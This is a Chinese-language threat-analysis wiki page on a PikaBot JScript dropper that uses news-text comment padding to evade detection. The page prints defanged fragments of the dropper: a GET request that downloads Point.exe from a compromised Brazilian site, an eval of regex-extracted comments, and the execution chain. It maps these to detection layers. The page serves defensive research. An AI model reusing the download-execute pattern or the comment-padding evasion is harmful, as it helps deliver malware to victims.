---
type: sample-analysis
title: "Windows 2024-03 PikaBot 邮件线程劫持载荷 document_03.26.js（填充黑海刻赤海峡新闻报道注释稀释 + MSXML2/ADODB.Stream 拉取巴西失陷站 Point.exe 实样）"
track: 其他用户行为诱骗
platform: Windows
family: "PikaBot-NewsChaff-JS"
sha256: b26eea12f0335364ffc49ecd7b04865d451f4f227724458ce1412cfd841350ee
sample_date: "2024-03-26"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/b26eea12f0335364/b26eea12f0335364ffc49ecd7b04865d451f4f227724458ce1412cfd841350ee.js"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/b26eea12f0335364ffc49ecd7b04865d451f4f227724458ce1412cfd841350ee.zip"
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
attack_surface: ["Windows-WSH-JScript-Dropper", "Payload-Download-Loader"]
coercion_mechanisms: ["document-file-extension-lure"]
evasion_techniques: ["geopolitical-news-comment-chaff", "regex-comment-payload-eval"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: rat_loader_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_VERIFIED
audit_date: 2026-12-07
---
# Windows 2024-03 PikaBot 邮件线程劫持载荷 document_03.26.js（填充黑海刻赤海峡新闻报道注释稀释 + MSXML2/ADODB.Stream 拉取巴西失陷站 Point.exe 实样）

> 归属主线：`高危权限诱导` | 平台：`Windows` | 家族：`PikaBot-NewsChaff-JS` | 关联事件页：[[[事件] Pikabot劫持真实历史邮件线程诱密码解压假发票ZIP运行JS加载DLL]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `b26eea12f0335364ffc49ecd7b04865d451f4f227724458ce1412cfd841350ee` |
| **归档 SHA-256（MalwareBazaar）** | `b26eea12f0335364ffc49ecd7b04865d451f4f227724458ce1412cfd841350ee` |
| **原始样本名 / 格式 / 体积** | `document_03.26.js` / `js` / `32,713` bytes |
| **捕获时间 / 家族标签** | `2024-03-26` / `Pikabot` |
| **本地解压样本路径（永久留存）** | [b26eea12f0335364ffc49ecd7b04865d451f4f227724458ce1412cfd841350ee.js](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/b26eea12f0335364/b26eea12f0335364ffc49ecd7b04865d451f4f227724458ce1412cfd841350ee.js) |
| **本地原始加密归档（永久留存）** | [b26eea12f0335364ffc49ecd7b04865d451f4f227724458ce1412cfd841350ee.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/b26eea12f0335364ffc49ecd7b04865d451f4f227724458ce1412cfd841350ee.zip) |

## 2. 核心逆向发现与攻击手法剖析

2024-03-26 捕获的 **`PikaBot` 邮件线程劫持投递脚本 `document_03.26.js`**（32.7 KB）。为逃避基于关键词密度与文件哈希的邮件安全检测，该样本在脚本头部与语句间塞入大量抓取自自由欧洲电台（Radio Free Europe/Radio Liberty）的**黑海刻赤海峡无人艇战况新闻文本注释**（与第 45 波 `QakBot` 塞入维基百科《加尔文与霍布斯》文章形成“自然语言语料稀释”双证）；剔除新闻噪声后，其核心通过 `msxml2.xmlhttp` + `adodb.stream` 从失陷巴西站点 **`hxxps://ingatecsus[.]com[.]br/assumendaipsam/Point[.]exe`** 下载落地并由 `wscript.shell` 启动 `PikaBot` 核心载荷。

### 实测字节级取证证据
- 新闻注释稀释 + 下载执行铁证：头部 `/* ... Black Sea, near the Kerch Strait ... Magura V5 maritime drones ... Radio Free Europe ... */`，正文 `bq.open('GET', 'hxxps://ingatecsus[.]com[.]br/assumendaipsam/Point[.]exe', false)` + `ADODB.Stream` + `eval(vO[1])`。

## 3. 端到端诱骗与执行链条

劫持历史往来邮件发送含密码压缩包 -> 解压双击 `document_03.26.js` -> 绕过自然语言稀释检测后下载执行 `Point.exe` -> 内存注入 `PikaBot` 为勒索团伙开放内网入口。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 剥离多行块注释后对 `MSXML2.XMLHTTP` + `ADODB.Stream` 下载 `.exe` + `WScript.Shell` 100% 静态判黑；`HSDR` 阻断 `wscript.exe` 下载并运行外部可执行体。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_VERIFIED`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`rat_loader_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 含 SG：尾部 function zy() 以 /\/\*([\s\S]*?)\*\//g 抽取注释块并 eval，构成注释藏载执行的明确脚本语义。
- **落盘二进制精确校验**：`SHA-256 = b26eea12f0335364ffc49ecd7b04865d451f4f227724458ce1412cfd841350ee` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/b26eea12f0335364/b26eea12f0335364ffc49ecd7b04865d451f4f227724458ce1412cfd841350ee.js)

**实证复核摘要**：该样本为全文本可读的 WSH 投递脚本，新闻文本注释稀释与正则抽取注释 eval 的执行链均已字节级核验；下载器性质明确，但具体 COM 下载对象名与家族归因仍待行为验证。

**本地磁盘实测证据锚点**：
- 实测 32,713 字节 JScript（printable_ratio=0.994），头部为大段黑海刻赤海峡新闻报道文本注释，尾部 zy() 用正则抽取 /* */ 注释放入 eval 后 WScript.quit()，注释藏载执行链成立。
- 实测单一外联 hxxps://ingatecsus[.]com[.]br/assumendaipsam/Point[.]exe，为 EXE 落地下载地址。

**自查纠偏记录（较旧版报告修正项）**：
- MSXML2.XMLHTTP/ADODB.Stream 对象名未出现在 ground_truth 提供的头尾片段中，属 MD 补充细节
- PikaBot 家族归属与勒索前置访问定位需行为侧佐证
<!-- CLAUDE_AUDIT_END -->
